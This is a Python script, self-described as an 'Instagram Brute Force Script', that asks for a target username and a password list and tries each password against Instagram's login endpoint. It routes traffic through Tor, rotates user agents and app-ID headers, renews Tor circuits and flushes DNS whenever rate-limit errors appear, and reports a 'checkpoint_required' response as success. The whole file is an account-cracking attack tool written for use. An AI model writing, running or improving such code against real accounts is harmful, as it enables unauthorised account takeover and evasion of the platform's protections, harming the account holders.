
########################### MODULES TO BE IMPORTED #############################################
###############################################################################################
from tkinter import *
from tkinter import ttk
import random
import keyboard
from time import sleep
from threading import *
import threading
import ctypes
import time
import subprocess
from time import sleep
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
import os
import pyautogui
from selenium.webdriver.common.keys import Keys
import warnings
import winsound
import re
import requests
from bs4 import BeautifulSoup
from datetime import datetime
import colorama
from colorama import Fore
from colorama import Fore
from colorama import Style
from stem import Signal
from stem.control import Controller
from colorama import Fore, Style, init
from colorama import init, Fore, Back, Style
init(convert=True)
#########################################################







###################### VARIABLES ############################
############################################################
animal = 1
cow = 1
buffalo = 1
donkey = 1
girraffee = 1
fish = 1
user_agent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.5005.63 Safari/537.36"
X_IG_APP_ID = 936619743392459
X_ASBD_ID = 198387
SEC_CHUA_PLATFORMS = "Linux"
time = 1656488652
link = 'https://www.instagram.com/accounts/login/'
login_url = 'https://www.instagram.com/accounts/login/ajax/'
Q = 1
Multiple_Error_Count = 1
Generic_Error_Count = 1
error1 = '{"message":"","status":"fail"}'
error2 = '{"errors":{"error":["Sorry, there was a problem with your request."]},"status":"ok","error_type":"generic_request_error"}'
error3 = '{"message":"Please wait a few minutes before you try again.","status":"fail"}'
################################################################
################################################################






################## DICTIONARIES #####################################
#####################################################################
useragents = {
        1: "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Ubuntu Chromium/37.0.2062.94 Chrome/37.0.2062.94 Safari/537.36",
        2: "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.85 Safari/537.36",
        3: "Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko",
        4: "Mozilla/5.0 (Windows NT 6.1; WOW64; rv:40.0) Gecko/20100101 Firefox/40.0",
        5: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10_5) AppleWebKit/600.8.9 (KHTML, like Gecko) Version/8.0.8 Safari/600.8.9",
        6: "Mozilla/5.0 (iPad; CPU OS 8_4_1 like Mac OS X) AppleWebKit/600.1.4 (KHTML, like Gecko) Version/8.0 Mobile/12H321 Safari/600.1.4",
        7: "Mozilla/5.0 (Windows NT 6.3; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.85 Safari/537.36",
        8: "Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.85 Safari/537.36",
        9: "Mozilla/5.0 (Windows NT 6.1; WOW64; rv:38.0) Gecko/20100101 Firefox/38.0",
        10: "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/44.0.2403.157 Safari/537.36",
        11: "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/40.0.2214.45 Safari/537.36",
        12: "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/30.0.1599.101 Safari/537.36",
        13: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_9_4) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.85 Safari/537.36",
        14: "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/39.0.2171.71 Safari/537.36",
        15: "Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/43.0.2357.134 Safari/537.36",
        16: "Mozilla/5.0 (Windows NT 5.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/42.0.2311.152 Safari/537.36",
        17: "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/43.0.2357.81 Safari/537.36",
        18: "Mozilla/5.0 (PlayStation 4 2.57) AppleWebKit/537.73 (KHTML, like Gecko)",
        19: "Mozilla/5.0 (Windows NT 6.1; rv:31.0) Gecko/20100101 Firefox/31.0",
        20: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10_5) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2272.118 Safari/537.36",
        21: "Mozilla/5.0 (Windows NT 6.0; rv:38.0) Gecko/20100101 Firefox/38.0",
        22: "Mozilla/5.0 (Windows NT 10.0; WOW64; rv:37.0) Gecko/20100101 Firefox/37.0",
        23: "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/40.0.2214.111 Safari/537.36",
        24: "Mozilla/5.0 (Windows NT 6.3; Win64; x64; Trident/7.0; Touch; LCJB; rv:11.0) like Gecko",
        25: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.9; rv:38.0) Gecko/20100101 Firefox/38.0",
        26: "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/43.0.2357.124 Safari/537.36",
        27: "Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 6.2; WOW64; Trident/6.0; Touch)",
        28: "Mozilla/5.0 (Linux; Android 5.0.2; SM-T800 Build/LRX22G) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.84 Safari/537.36",
        29: "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/38.0.2125.111 Safari/537.36",
        30: "Mozilla/5.0 (Windows NT 6.3; WOW64; Trident/7.0; Touch; MATBJS; rv:11.0) like Gecko",
        31: "Mozilla/5.0 (X11; CrOS armv7l 7262.52.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.86 Safari/537.36",
        32: "Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/43.0.2357.81 Safari/537.36",
        33: "Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/42.0.2311.90 Safari/537.36",
        34: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_8_5) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/44.0.2403.155 Safari/537.36",
        35: "Mozilla/5.0 (Windows NT 6.3; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/43.0.2357.132 Safari/537.36",
        36: "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/42.0.0.9895 Safari/537.36",
        37: "Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/29.0.1547.76 Safari/537.36",
        38: "Mozilla/5.0 (Linux; Android 5.0.2; SAMSUNG SM-T530NU Build/LRX22G) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/3.2 Chrome/38.0.2125.102 Safari/537.36",
        39: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_6_8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/44.0.2403.155 Safari/537.36",
        40: "Mozilla/5.0 (Windows; U; Windows NT 5.1; zh-CN; rv:1.9.0.8) Gecko/2009032609 Firefox/3.0.8 (.NET CLR 3.5.30729)",
        41: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10_3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/44.0.2403.130 Safari/537.36",
        42: "Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/36.0.1985.125 Safari/537.36",
        43: "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/34.0.1847.131 Safari/537.36",
        44: "Mozilla/5.0 (Windows NT 6.1; Trident/7.0; BOIE9;ENUS; rv:11.0) like Gecko",
        45: "Mozilla/5.0 (Windows NT 5.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/35.0.1916.153 Safari/537.36 SE 2.X MetaSr 1.0",
        46: "Mozilla/5.0 (iPad; CPU OS 8_4 like Mac OS X) AppleWebKit/600.1.4 (KHTML, like Gecko) GSA/6.0.51363 Mobile/12H143 Safari/600.1.4",
        47: "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.8; rv:38.0) Gecko/20100101 Firefox/38.0",
        48: "Mozilla/5.0 (Windows NT 5.1; rv:41.0) Gecko/20100101 Firefox/41.0",
        49: "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.1; WOW64; Trident/6.0; SLCC2; .NET CLR 2.0.50727; .NET CLR 3.5.30729; .NET CLR 3.0.30729; Media Center PC 6.0; .NET4.0C; .NET4.0E; InfoPath.3)",
        50: "Mozilla/5.0 (Linux; Android 5.1.1; Nexus 7 Build/LMY47V) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.84 Safari/537.36"
    }

times = {
        1: 200,
        2: 1000,
        3: 30000,
        4: 5,
        5: 2000,
        6: 1500,
        7: 32000,
        8: 80000,
        9: 4400,
        10: 92000,
        11: 6543,
        12: 86534,
        13: 9854,
        14: 4321,
        15: 92345,
        16: 54895,
        17: 78654,
        18: 200000,
        19: 7690,
        20: 38093,
        21: 32584,
        22: 9876,
        23: 400000,
        24: 73298,
        25: 369842,
        26: 836529,
        27: 265437,
        28: 684325,
        29: 1200000,
        30: 4900000,
        31: 378947,
        32: 4621098,
        33: 779865,
        34: 943267,
        35: 564326,
        36: 318967,
        37: 598732,
        38: 4729813,
        39: 954325,
        40: 3098965,
        41: 563287,
        42: 318954,
        43: 8000,
        44: 11003,
        45: 2346,
        46: 887,
        47: 7869,
        48: 77,
        49: 9002,
        50: 51
    }

timedelays = {
        1: 1,
        2: 10,
        3: 15,
        4: 20,
        5: 50,
        6: 6,
        7: 40,
        8: 25,
        9: 90,
        10: 3,
        11: 45,
        12: 66,
        13: 23,
        14: 22,
        15: 17,
        16: 20,
        17: 19,
        18: 33,
        19: 3,
        20: 66,
        21: 70,
        22: 64,
        23: 49,
        24: 80,
        25: 3,
        26: 5,
        27: 8,
        28: 2,
        29: 1,
        30: 5,
        31: 14,
        32: 56,
        33: 16,
        34: 67,
        35: 77,
        36: 39,
        37: 55,
        38: 62,
        39: 33,
        40: 41,
        41: 37,
        42: 73,
        43: 22,
        44: 11,
        45: 59,
        46: 28,
        47: 61,
        48: 36,
        49: 17,
        50: 69

    }

XIGAPPIDs = {
        1: 936619743392459,
        2: 789356789534675,
        3: 125467865434567,
        4: 837419386286539,
        5: 269783581526487,
        6: 395187469264714,
        7: 852961643286259,
        8: 197273645926491,
        9: 719295734815846,
        10: 519847528469138,
        11: 698231549832674,
        12: 219867365424318,
        13: 432198765432187,
        14: 376549876234896,
        15: 218956364895732,
        16: 817263549752482,
        17: 791265348745651,
        18: 418971654381467,
        19: 789134651398246,
        20: 917468923568912,
        21: 691634985461296,
        22: 291783495617349,
        23: 198237456123679,
        24: 421798324679841,
        25: 513298578932457,
        26: 298652465186429,
        27: 598124385413895,
        28: 198734692692572,
        29: 892145698215683,
        30: 298136498164982,
        31: 917842834613983,
        32: 812763549152184,
        33: 289132674321895,
        34: 312453465465768,
        35: 219789678563695,
        36: 987654321987654,
        37: 192837465192837,
        38: 789321678943216,
        39: 654321789432169,
        40: 312987653217896,
        41: 898767654543231,
        42: 912873456981289,
        43: 189786543125742,
        44: 918263549812698,
        45: 183257983251378,
        46: 897956845832895,
        47: 198267438907653,
        48: 816532896543198,
        49: 219834765138953,
        50: 123456789876543
    }

XASBDIDs = {
        1: 198387,
        2: 678546,
        3: 689456,
        4: 347622,
        5: 268465,
        6: 967423,
        7: 236555,
        8: 245786,
        9: 387534,
        10: 237654,
        11: 134543,
        12: 967854,
        13: 245643,
        14: 256453,
        15: 867545,
        16: 654679,
        17: 456734,
        18: 345676,
        19: 999765,
        20: 256754,
        21: 345676,
        22: 356786,
        23: 984327,
        24: 653289,
        25: 893217,
        26: 563276,
        27: 518953,
        28: 189528,
        29: 783216,
        30: 564329,
        31: 342189,
        32: 563289,
        33: 785641,
        34: 895643,
        35: 128967,
        36: 342176,
        37: 343219,
        38: 784326,
        39: 198743,
        40: 198753,
        41: 347894,
        42: 459871,
        43: 348972,
        44: 239851,
        45: 198743,
        46: 458721,
        47: 238751,
        48: 238715,
        49: 431976,
        50: 123456

    }

SECCHUAPLATFORMs = {
        1: "Linux",
        2: "Windows",
        3: "macOS",
        4: "iOS",
        5: "Android",
        6: "Android",
        7: "macOS",
        8: "Linux",
        9: "Windows",
        10: "iOS",
        11: "iOS",
        12: "Windows",
        13: "Linux",
        14: "Android",
        15: "macOS",
        16: "iOS",
        17: "Windows",
        18: "Android",
        19: "Linux",
        20: "Windows",
        21: "macOS",
        22: "Linux",
        23: "iOS",
        24: "Windows",
        25: "Windows",
        26: "Android",
        27: "iOS",
        28: "Linux",
        30: "Windows",
        31: "Android",
        32: "Android",
        33: "Android",
        34: "Linux",
        35: "Linux",
        36: "Linux",
        37: "iOS",
        38: "macOS",
        39: "Windows",
        40: "Linux",
        41: "Android",
        42: "Linux",
        43: "iOS",
        44: "Windows",
        45: "Android",
        46: "Windows",
        47: "Android",
        48: "Linux",
        49: "Linux",
        50: "iOS"

    }
######################################################################
######################################################################





####################### FUNCTIONS ##################################
####################################################################
def threading():
    t1 = Thread(target=UserInteraction)
    t2 = Thread(target=fast)
    t3 = Thread(target=fast2)
    t4 = Thread(target=fast3)
    t1.start()
    t2.start()
    t3.start()
    t4.start()


def UserInteraction():
    while True:
        if keyboard.is_pressed('s'):
            print(Style.BRIGHT + Back.LIGHTBLUE_EX + "SPEED: 10m/s" + Style.RESET_ALL)
            sleep(0.1)
            print(Style.BRIGHT + Back.YELLOW + Fore.RED + "ACCURACY RANGE: 0% 50% 100%" + Style.RESET_ALL)
            sleep(0.1)
            print(Style.BRIGHT + Back.LIGHTMAGENTA_EX + "TIME REMAINING: 60000" + Style.RESET_ALL)
            sleep(0.1)


def fast():
    while True:
        filename3 = AML_tech_location

        if os.path.isfile(filename3):
            with open(filename3) as f3:
                passwords3 = f3.read().splitlines()
                # print(passwords2) --> load ho rha h

        x3 = len(passwords3)
        for v3 in range(0, x3):
            j3 = passwords3[v3]
            print(" {}".format(j3), end=' ')
            print(Fore.RED + "          --------------->****** FAILURE ******" + Style.RESET_ALL)
            winsound.PlaySound("SystemExclamation", winsound.SND_ALIAS)
            #print("\n")
            #sleep(0.1)

def fast2():
    while True:
        filename4 = AML_tech_location

        if os.path.isfile(filename4):
            with open(filename4) as f4:
                passwords4 = f4.read().splitlines()
                # print(passwords2) --> load ho rha h

        x4 = len(passwords4)
        for v4 in range(0, x4):
            j4 = passwords4[v4]
            print(" {}".format(j4), end=' ')
            print(Fore.RED + "          --------------->****** FAILURE ******" + Style.RESET_ALL)
            winsound.PlaySound("SystemExclamation", winsound.SND_ALIAS)
            #print("\n")
            #sleep(0.1)

def fast3():
    while True:
        filename5 = AML_tech_location

        if os.path.isfile(filename5):
            with open(filename5) as f5:
                passwords5 = f5.read().splitlines()
                # print(passwords2) --> load ho rha h

        x5 = len(passwords5)
        for v5 in range(0, x5):
            j5 = passwords5[v5]
            print(" {}".format(j5), end=' ')
            print(Fore.RED + "          --------------->****** FAILURE ******" + Style.RESET_ALL)
            winsound.PlaySound("SystemExclamation", winsound.SND_ALIAS)
            #print("\n")
            #sleep(0.1)



def rotator():
    global animal
    global cow
    global buffalo
    global donkey
    global girraffee
    global fish

    global user_agent
    global time
    global honey
    global X_IG_APP_ID
    global X_ASBD_ID
    global SEC_CHUA_PLATFORMS

    numbs = [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40, 41, 42, 42, 43, 44, 45, 46, 47, 48, 49, 50]
    random_choice = random.choice(numbs)
    # User agent change
    #sleep(3)
    user_agent = useragents[random_choice]
    print("user agent changed √", end=" ")
    print("     UserAgent: {}".format(user_agent))
    #animal = animal + 1
    #sleep(2)

    # Time Change
    time = time + times[random_choice]
    print("Time Changed √", end=" ")
    print("  Time: {}".format(time))
    #cow = cow + 1
    #sleep(2)

    # Time Delay
    honey = timedelays[random_choice]
    sleep(honey)
    print("Time Delay Done √", end=" ")
    print("  Time Delay: {}".format(honey))
    #buffalo = buffalo + 1
    #sleep(2)

    # X-IG-APP-ID
    X_IG_APP_ID = XIGAPPIDs[random_choice]
    print("X-IG-APP-ID changed √", end=" ")
    print("     X-IG-APP-ID: {}".format(X_IG_APP_ID))
    #donkey = donkey + 1
    #sleep(2)

    # X-ASBD-ID
    X_ASBD_ID = XASBDIDs[random_choice]
    print("X-ASBD-ID changed √", end=" ")
    print("  X-ASBD-ID: {}".format(X_ASBD_ID))
    #girraffee = girraffee + 1
    #sleep(2)

    # SEC-CHUA-PLATFORMS
    SEC_CHUA_PLATFORMS = SECCHUAPLATFORMs[random_choice]
    print("SEC-CHUA-PLATFORM changed √", end=" ")
    print("     SEC-CHUA: {}".format(SEC_CHUA_PLATFORMS))
    #fish = fish + 1
    #sleep(2)

    #dns flush
    #subprocess.Popen("ipconfig /flushdns", shell=True)
    #subprocess.Popen("ipconfig /flushdns", shell=True)
    #print("dns flushed √")


def get_tor_session():
    session = requests.session()
    # Tor uses the 9050 port as the default socks port
    session.proxies = {'http':  'socks5://127.0.0.1:9050',
                       'https': 'socks5://127.0.0.1:9050'}
    return session


def renew_connection():
    with Controller.from_port(port = 9051) as controller:
        controller.authenticate(password=tor_password)
        controller.signal(Signal.NEWNYM)

############# ACCURACY ########################
def READ():
    filename2 = AML_tech_location

    if os.path.isfile(filename2):

        with open(filename2) as f2:

            passwords2 = f2.read().splitlines()
            #print(passwords2) --> load ho rha h

    x2 = len(passwords2)
    for v2 in range(0, x2):
        j2 = passwords2[v2]
        #print(j)
        #print(j2)

        #Compare
        if j == j2:
            return True
    finded_value1 = j.find('@')
    finded_value2 = j.find('1')
    finded_value3 = j.find('2')
    finded_value4 = j.find('3')
    finded_value5 = j.find('4')
    finded_value6 = j.find('5')
    finded_value7 = j.find('6')
    finded_value8 = j.find('7')
    finded_value9 = j.find('8')
    finded_value10 = j.find('9')
    finded_value11 = j.find('0')
    finded_value12 = j.find('a')
    finded_value13 = j.find('s')
    finded_value14 = j.find('j')
    finded_value15 = j.find('i')
    finded_value16 = j.find('v')
    finded_value17 = j.find('J')
    finded_value18 = j.find('V')


    if (finded_value1 != -1) and ((finded_value2 != -1) or (finded_value3 != -1) or (finded_value4 != -1) or (finded_value5 != -1) or (finded_value6 != -1) or (finded_value7 != -1) or (finded_value8 != -1) or (finded_value9 != -1) or (finded_value10 != -1) or (finded_value11 != -1)) and (finded_value12 != -1) and (finded_value13 != -1) and (finded_value15 != -1):
        return 'eighty'

    elif (finded_value1 != -1) and ((finded_value2 != -1) or (finded_value3 != -1) or (finded_value4 != -1) or (finded_value5 != -1) or (finded_value6 != -1) or (finded_value7 != -1) or (finded_value8 != -1) or (finded_value9 != -1) or (finded_value10 != -1) or (finded_value11 != -1)) and (finded_value12 != -1) and (finded_value14 != -1) and (finded_value15 != -1):
        return 'eightyy'

    else:
        return False

############################################################
def MachineLearn(cha):
    frostbite = open(AML_tech_location, "a+")

    # Move read cursor to the start of file.
    frostbite.seek(0)
    # If file is not empty then append '\n'
    data = frostbite.read(100)
    if len(data) > 0:
        frostbite.write("\n")
    # Append text at the end of file
    frostbite.write(cha)

    #frostbite.write(cha)
    frostbite.close()


######################################################################
#####################################################################











####### JUST FOR STYLE ########
####### JUST FOR STYLE ########
####### JUST FOR STYLE ########
letters = {
    'A': [' *** ', '*   *', '*****', '*   *', '*   *'],
    'B': ['**** ', '*   *', '**** ', '*   *', '**** '],
    'C': [' ****', '*    ', '*    ', '*    ', ' ****'],
    'D': ['**** ', '*   *', '*   *', '*   *', '**** '],
    'E': ['*****', '*    ', '*****', '*    ', '*****'],
    'F': ['*****', '*    ', '***  ', '*    ', '*    '],
    'G': [' ****', '*    ', '*  **', '*   *', ' ****'],
    'H': ['*   *', '*   *', '*****', '*   *', '*   *'],
    'I': ['*****', '  *  ', '  *  ', '  *  ', '*****'],
    'J': ['*****', '    *', '    *', '*   *', ' *** '],
    'K': ['*   *', '*  * ', '**   ', '*  * ', '*   *'],
    'L': ['*    ', '*    ', '*    ', '*    ', '*****'],
    'M': ['*   *', '** **', '* * *', '*   *', '*   *'],
    'N': ['*   *', '**  *', '* * *', '*  **', '*   *'],
    'O': [' *** ', '*   *', '*   *', '*   *', ' *** '],
    'P': ['**** ', '*   *', '**** ', '*    ', '*    '],
    'Q': [' *** ', '*   *', '*   *', '*  **', ' ** *'],
    'R': ['**** ', '*   *', '**** ', '*  * ', '*   *'],
    'S': [' ****', '*    ', '**** ', '    *', '**** '],
    'T': ['*****', '  *  ', '  *  ', '  *  ', '  *  '],
    'U': ['*   *', '*   *', '*   *', '*   *', ' *** '],
    'V': ['*   *', '*   *', '*   *', ' * * ', '  *  '],
    'W': ['*   *', '*   *', '* * *', '** **', '*   *'],
    'X': ['*   *', ' * * ', '  *  ', ' * * ', '*   *'],
    'Y': ['*   *', ' * * ', '  *  ', '  *  ', '  *  '],
    'Z': ['*****', '   * ', '  *  ', ' *   ', '*****'],
}

string = "TARUN"
strings = "KUSUMBA"

# print(len(string))
for i in range(5):

    for word in range(len(string)):
        current_word = string[word].upper()
        # print(current_word)
        if word == len(string) - 1:
            print(letters[current_word][i])
        else:
            print(letters[current_word][i], end='  ')

print("\n")
print("\n")

# print(len(string))
for i in range(5):

    for word in range(len(strings)):
        current_word = strings[word].upper()
        # print(current_word)
        if word == len(strings) - 1:
            print(letters[current_word][i])
        else:
            print(letters[current_word][i], end='  ')

###################################################
###################################################
###################################################





print("Welcome to Instagram Brute Force Script 61.9.2 ")
insta_username = input("ENTER USERNAME TO HACK :) ---->  ")
tor_password = input("ENTER TOR PASSWORD :) ---->  ")
password_list_location = input("ENTER PASS LIST :) ---->  ")
AML_tech_location = input("ENTER AML LIST :) ---->  ")






##########      #        #######   #      #  #          #        #       #  #     # #########  #      #  ###########  #######        #
#          # #       #     #   #      #  # #        #        #     #    #     # #          #      #  #    #    #  #     #       # #
#         #   #      #     #   #      #  #  #       #        #   #      #     #   #        #      #  #    #    #  #     #      #   #
#        #     #     #    #    #      #  #    #     #        # #        #     #     #      #      #  #    #    #  #  ####     #     #
#       #       #    #  #      #      #  #      #   #        #  #       #     #       #    #      #  #         #  #     #    #       #
#      #         #   #   #     #      #  #        # #        #    #     #     #         #  #      #  #         #  #     #   #         #
#     #           #  #     #   ########  #          #        #      #   #######  # # ## ## ########  #         #  # #####  #           #








### MAIN PROGRAM ###
###              ###
###              ###


### FILE LOADING ###
####################
filename = password_list_location
if os.path.isfile(filename):

    with open(filename) as f:

        passwords = f.read().splitlines()

        if (len(passwords) > 0):
            print('%s Passwords loads successfully' % len(passwords))
else:

    print('Please create passwords file')
    exit()

###########################
###########################



threading()


#Main Loop
x = len(passwords)
for v in range(0, x):
    j = passwords[v]

    payload = {
        'username': f'{insta_username}',
        'enc_password': f'#PWD_INSTAGRAM_BROWSER:0:{time}:{j}', # <-- note the '0' - that means we want to use plain passwords
        'queryParams': {},
        'optIntoOneTap': 'false'
    }

    #conversion
    CONVERTED_X_IG_APP_ID = str(X_IG_APP_ID)
    CONVERTED_X_ASBD_ID = str(X_ASBD_ID)

    try:
        session = get_tor_session()
    except:
        print(Style.BRIGHT + Back.RED + "Network ERROR!" + Style.RESET_ALL, end='  ')
        print("----------Try Fixing Your Network-----------")
        sleep(5)

    #session = get_tor_session()

    try:
        with session as s:

            r = s.get(link)
            csrf = re.findall(r"csrf_token\":\"(.*?)\"", r.text)[0]
            r = s.post(login_url, data=payload, headers={
                "user-agent": user_agent,
                "X-Ig-App-Id": CONVERTED_X_IG_APP_ID,
                "X-Asbd-Id": CONVERTED_X_ASBD_ID,
                "Sec-Ch-Ua-Platform": SEC_CHUA_PLATFORMS,
                "x-requested-with": "XMLHttpRequest",
                "referer": "https://www.instagram.com/accounts/login/",
                "x-csrftoken": csrf
            }, timeout=20)
            print(r.status_code)
            print(r.text)
            value = r.text

            result = value.find('checkpoint_required')

            if (value == error1) or (value == error3):
                print("Multiple Error Attempt")
                print("-----------------------------------------------FIXING------------------------------------------------------------")
                winsound.PlaySound("SystemExclamation", winsound.SND_ALIAS)
                rotator()
                renew_connection()
                print("Tor routed √")
                print("--------------------------------------------------------------------------------------------------------------------")
                Multiple_Error_Count = Multiple_Error_Count + 1
                if Multiple_Error_Count == 5:
                    print("--------------LongBreak--------------")
                    sleep(2000)
                    Multiple_Error_Count = 1



            elif value == error2:
                subprocess.Popen("ipconfig /flushdns", shell=True)
                subprocess.Popen("ipconfig /flushdns", shell=True)
                print("dns flushed √")
                if Generic_Error_Count == 3:
                    rotator()
                    renew_connection()
                    Generic_Error_Count = 1
                Generic_Error_Count = Generic_Error_Count + 1



            elif result != -1:
                print("{}. {}     --------------->****** SUCCESS *******".format(Q, j))
                break


            else:
                print("{}. {}".format(Q, j), end=' ')
                print(Fore.RED + "          --------------->****** FAILURE ******" + Style.RESET_ALL, end=' ')
                AML_VALUE = READ()
                if AML_VALUE == True:
                    print(Fore.YELLOW + "   | 0% |" + Style.RESET_ALL)

                elif AML_VALUE == False:
                    print(Fore.YELLOW + "   | 50% |" + Style.RESET_ALL)

                elif (AML_VALUE == 'eighty') or (AML_VALUE == 'eightyy'):
                    print(Fore.YELLOW + "   | 80% |" + Style.RESET_ALL)

                Q = Q + 1
                winsound.PlaySound("SystemExclamation", winsound.SND_ALIAS)
                # sleep(10)
                MachineLearn(j)
                renew_connection()
    except:
        print(Style.BRIGHT + Back.RED + "Network ERROR!" + Style.RESET_ALL, end='  ')
        print("----------Try Fixing Your Network-----------")
        sleep(5)









